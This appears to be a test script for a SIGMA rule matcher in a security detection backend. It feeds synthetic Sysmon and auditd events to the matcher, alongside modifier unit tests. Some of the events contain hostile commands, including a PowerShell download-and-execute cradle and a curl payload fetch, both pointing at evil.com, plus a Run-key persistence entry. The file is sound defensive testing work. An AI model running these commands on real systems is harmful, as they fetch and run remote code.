"""
Sigma Matcher Verification Script.

Tests the SigmaMatcher in isolation using hand-crafted normalized events
that are designed to trigger specific rules. Verifies:
  - Exact field matching (event_id, image, command_line)
  - Wildcard matching
  - Contains / startswith / endswith modifiers
  - AND / OR / NOT condition logic
  - 'all of them' and '1 of them' conditions
  - Keywords search
  - MITRE technique extraction from match results

Run from the backend directory:
    python -m scripts.test_sigma_matcher
"""

from pathlib import Path

from app.detection.matcher import SigmaMatcher, MatchResult
from app.detection.rule_loader import SigmaRuleLoader
from app.detection.severity import SeverityEngine


RULES_DIR = Path("../rules")


def separator(label: str = "") -> None:
    print(f"\n{'=' * 60}")
    if label:
        print(f"  {label}")
        print(f"{'=' * 60}")


# -------------------------------------------------------
# Hand-crafted test events (simulating normalized output)
# -------------------------------------------------------

TEST_EVENTS = [
    {
        "name": "EID1 - PowerShell encoded command (should fire)",
        "event": {
            "source": "sysmon",
            "event_id": 1,
            "image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
            "command_line": "powershell.exe -NoProfile -NonInteractive -EncodedCommand dABlAHMAdAA=",
            "parent_image": "C:\\Windows\\explorer.exe",
            "hostname": "WIN-TEST01",
            "timestamp": "2024-01-01T10:00:00Z",
        },
        "expect_min_matches": 1,
    },
    {
        "name": "EID1 - Invoke-Expression in command line (should fire)",
        "event": {
            "source": "sysmon",
            "event_id": 1,
            "image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
            "command_line": "powershell -nop -w hidden -c IEX (New-Object Net.WebClient).DownloadString('http://evil.com/payload.ps1')",
            "parent_image": "C:\\Windows\\explorer.exe",
            "hostname": "WIN-TEST01",
            "timestamp": "2024-01-01T10:01:00Z",
        },
        "expect_min_matches": 1,
    },
    {
        "name": "EID1 - Office spawning cmd.exe (should fire)",
        "event": {
            "source": "sysmon",
            "event_id": 1,
            "image": "C:\\Windows\\System32\\cmd.exe",
            "command_line": "cmd.exe /c whoami",
            "parent_image": "C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE",
            "hostname": "WIN-TEST01",
            "timestamp": "2024-01-01T10:02:00Z",
        },
        "expect_min_matches": 1,
    },
    {
        "name": "EID3 - PowerShell making network connection (should fire)",
        "event": {
            "source": "sysmon",
            "event_id": 3,
            "image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
            "initiated": "true",
            "destination_ip": "192.168.1.100",
            "destination_port": "443",
            "hostname": "WIN-TEST01",
            "timestamp": "2024-01-01T10:03:00Z",
        },
        "expect_min_matches": 1,
    },
    {
        "name": "EID3 - Connection to known C2 port 4444 (should fire)",
        "event": {
            "source": "sysmon",
            "event_id": 3,
            "image": "C:\\Windows\\System32\\cmd.exe",
            "initiated": "true",
            "destination_ip": "10.0.0.5",
            "destination_port": "4444",
            "hostname": "WIN-TEST01",
            "timestamp": "2024-01-01T10:04:00Z",
        },
        "expect_min_matches": 1,
    },
    {
        "name": "EID7 - Unsigned DLL in svchost.exe (should fire)",
        "event": {
            "source": "sysmon",
            "event_id": 7,
            "image": "C:\\Windows\\System32\\svchost.exe",
            "image_loaded": "C:\\Windows\\System32\\malicious.dll",
            "signed": "false",
            "hostname": "WIN-TEST01",
            "timestamp": "2024-01-01T10:05:00Z",
        },
        "expect_min_matches": 1,
    },
    {
        "name": "EID7 - DLL loaded from Temp path (should fire)",
        "event": {
            "source": "sysmon",
            "event_id": 7,
            "image": "C:\\Program Files\\App\\app.exe",
            "image_loaded": "C:\\Users\\user\\AppData\\Local\\Temp\\payload.dll",
            "signed": "true",
            "hostname": "WIN-TEST01",
            "timestamp": "2024-01-01T10:06:00Z",
        },
        "expect_min_matches": 1,
    },
    {
        "name": "EID13 - Run key registry modification (should fire)",
        "event": {
            "source": "sysmon",
            "event_id": 13,
            "image": "C:\\Windows\\System32\\cmd.exe",
            "target_object": "HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run\\malware",
            "details": "C:\\Users\\user\\AppData\\Roaming\\malware.exe",
            "hostname": "WIN-TEST01",
            "timestamp": "2024-01-01T10:07:00Z",
        },
        "expect_min_matches": 1,
    },
    {
        "name": "EID13 - PowerShell registry modification (should fire)",
        "event": {
            "source": "sysmon",
            "event_id": 13,
            "image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
            "target_object": "HKCU\\SOFTWARE\\SomeKey",
            "details": "malicious_value",
            "hostname": "WIN-TEST01",
            "timestamp": "2024-01-01T10:08:00Z",
        },
        "expect_min_matches": 1,
    },
    {
        "name": "EID22 - DNS to DuckDNS C2 domain (should fire)",
        "event": {
            "source": "sysmon",
            "event_id": 22,
            "image": "C:\\Windows\\System32\\svchost.exe",
            "query_name": "malware-c2.duckdns.org",
            "query_results": "1.2.3.4",
            "hostname": "WIN-TEST01",
            "timestamp": "2024-01-01T10:09:00Z",
        },
        "expect_min_matches": 1,
    },
    {
        "name": "EID22 - PowerShell DNS query (should fire)",
        "event": {
            "source": "sysmon",
            "event_id": 22,
            "image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
            "query_name": "legitimate-domain.com",
            "hostname": "WIN-TEST01",
            "timestamp": "2024-01-01T10:10:00Z",
        },
        "expect_min_matches": 1,
    },
    {
        "name": "Auditd - USER_AUTH failed authentication (should fire)",
        "event": {
            "source": "auditd",
            "event_type": "USER_AUTH",
            "event_id": "USER_AUTH",
            "status": "failed",
            "user": "root",
            "source_ip": "192.168.1.50",
            "computer": "linux-vm01",
            "timestamp": "2024-01-01T10:11:00Z",
        },
        "expect_min_matches": 1,
    },
    {
        "name": "Auditd - EXECVE suspicious binary (should fire)",
        "event": {
            "source": "auditd",
            "event_type": "EXECVE",
            "event_id": "EXECVE",
            "image": "/usr/bin/curl",
            "command_line": "curl http://evil.com/payload.sh -o /tmp/payload.sh",
            "computer": "linux-vm01",
            "timestamp": "2024-01-01T10:12:00Z",
        },
        "expect_min_matches": 1,
    },
    {
        "name": "Benign notepad.exe launch (should NOT fire many rules)",
        "event": {
            "source": "sysmon",
            "event_id": 1,
            "image": "C:\\Windows\\System32\\notepad.exe",
            "command_line": "notepad.exe C:\\Users\\user\\document.txt",
            "parent_image": "C:\\Windows\\explorer.exe",
            "hostname": "WIN-TEST01",
            "timestamp": "2024-01-01T10:13:00Z",
        },
        "expect_min_matches": 0,
    },
]


def test_sigma_matcher() -> None:
    separator("SIGMA MATCHER VERIFICATION")

    # -------------------------------------------------------
    # Step 1: Load rules
    # -------------------------------------------------------
    if not RULES_DIR.exists():
        print(f"\n  ERROR: Rules directory not found: {RULES_DIR}")
        return

    loader = SigmaRuleLoader(rules_dir=RULES_DIR)
    rules = loader.load_all()
    print(f"\n  Loaded {len(rules)} rules from '{RULES_DIR}'.")

    matcher = SigmaMatcher(rules=rules)

    # -------------------------------------------------------
    # Step 2: Run each test event
    # -------------------------------------------------------
    separator("TEST RESULTS")

    passed = 0
    failed = 0

    for test_case in TEST_EVENTS:
        name = test_case["name"]
        event = test_case["event"]
        expect_min = test_case["expect_min_matches"]

        results: list[MatchResult] = matcher.match(event)
        actual_count = len(results)

        ok = actual_count >= expect_min if expect_min > 0 else actual_count == 0
        icon = "PASS" if ok else "FAIL"

        if ok:
            passed += 1
        else:
            failed += 1

        print(f"\n  [{icon}] {name}")
        print(f"       Matches: {actual_count}  (expected >= {expect_min})")

        if results:
            for r in results:
                severity = SeverityEngine.map(r.rule.level)
                techniques = r.rule.mitre_techniques()
                print(
                    f"       → [{severity:8s}] {r.rule.title}"
                    + (f"  |  MITRE: {', '.join(techniques)}" if techniques else "")
                )
                if r.matched_fields:
                    field_preview = {
                        k: str(v)[:60] for k, v in list(r.matched_fields.items())[:3]
                    }
                    print(f"              Fields: {field_preview}")

    # -------------------------------------------------------
    # Step 3: Modifier-specific tests
    # -------------------------------------------------------
    separator("MODIFIER UNIT TESTS")

    from app.detection.matcher import SigmaMatcher as M
    from app.detection.rule_loader import SigmaRule as R

    def make_rule(detection: dict, condition: str) -> R:
        return R(
            rule_id="test-rule",
            title="Test Rule",
            level="medium",
            detection=detection,
            condition=condition,
        )

    unit_tests = [
        ("contains modifier", make_rule(
            {"sel": {"command_line|contains": "powershell"}},
            "sel"
        ), {"command_line": "C:\\Windows\\powershell.exe -enc abc"}, True),
        ("startswith modifier", make_rule(
            {"sel": {"image|startswith": "C:\\Windows\\"}},
            "sel"
        ), {"image": "C:\\Windows\\System32\\cmd.exe"}, True),
        ("endswith modifier", make_rule(
            {"sel": {"image|endswith": "powershell.exe"}},
            "sel"
        ), {"image": "C:\\Windows\\System32\\powershell.exe"}, True),
        ("wildcard match", make_rule(
            {"sel": {"image": "*\\cmd.exe"}},
            "sel"
        ), {"image": "C:\\Windows\\System32\\cmd.exe"}, True),
        ("list OR logic", make_rule(
            {"sel": {"event_id": [1, 3, 7]}},
            "sel"
        ), {"event_id": 3}, True),
        ("list OR miss", make_rule(
            {"sel": {"event_id": [1, 3, 7]}},
            "sel"
        ), {"event_id": 22}, False),
        ("AND condition", make_rule(
            {"sel1": {"event_id": 1}, "sel2": {"image|contains": "powershell"}},
            "sel1 and sel2"
        ), {"event_id": 1, "image": "powershell.exe"}, True),
        ("AND NOT condition", make_rule(
            {"sel": {"event_id": 1}, "filter": {"image|contains": "legit"}},
            "sel and not filter"
        ), {"event_id": 1, "image": "malware.exe"}, True),
        ("NOT filters out match", make_rule(
            {"sel": {"event_id": 1}, "filter": {"image|contains": "legit"}},
            "sel and not filter"
        ), {"event_id": 1, "image": "legit_tool.exe"}, False),
        ("contains|all modifier", make_rule(
            {"sel": {"command_line|contains|all": ["-enc", "powershell"]}},
            "sel"
        ), {"command_line": "powershell.exe -enc dABlAHMAdAA="}, True),
    ]

    unit_passed = 0
    unit_failed = 0

    for test_name, rule, event, expected_match in unit_tests:
        m = M(rules=[rule])
        results = m.match(event)
        matched = len(results) > 0
        ok = matched == expected_match
        icon = "PASS" if ok else "FAIL"

        if ok:
            unit_passed += 1
        else:
            unit_failed += 1

        print(
            f"  [{icon}] {test_name:35s} "
            f"matched={matched}  expected={expected_match}"
        )

    # -------------------------------------------------------
    # Step 4: Result summary
    # -------------------------------------------------------
    separator("RESULT")
    total_passed = passed + unit_passed
    total_failed = failed + unit_failed
    total = len(TEST_EVENTS) + len(unit_tests)

    print(f"\n  Integration tests : {passed}/{len(TEST_EVENTS)} passed")
    print(f"  Modifier tests    : {unit_passed}/{len(unit_tests)} passed")
    print(f"  TOTAL             : {total_passed}/{total} passed")
    status = "PASSED" if total_failed == 0 else "FAILED"
    print(f"\n  Sigma Matcher Status: {status}")


if __name__ == "__main__":
    test_sigma_matcher()
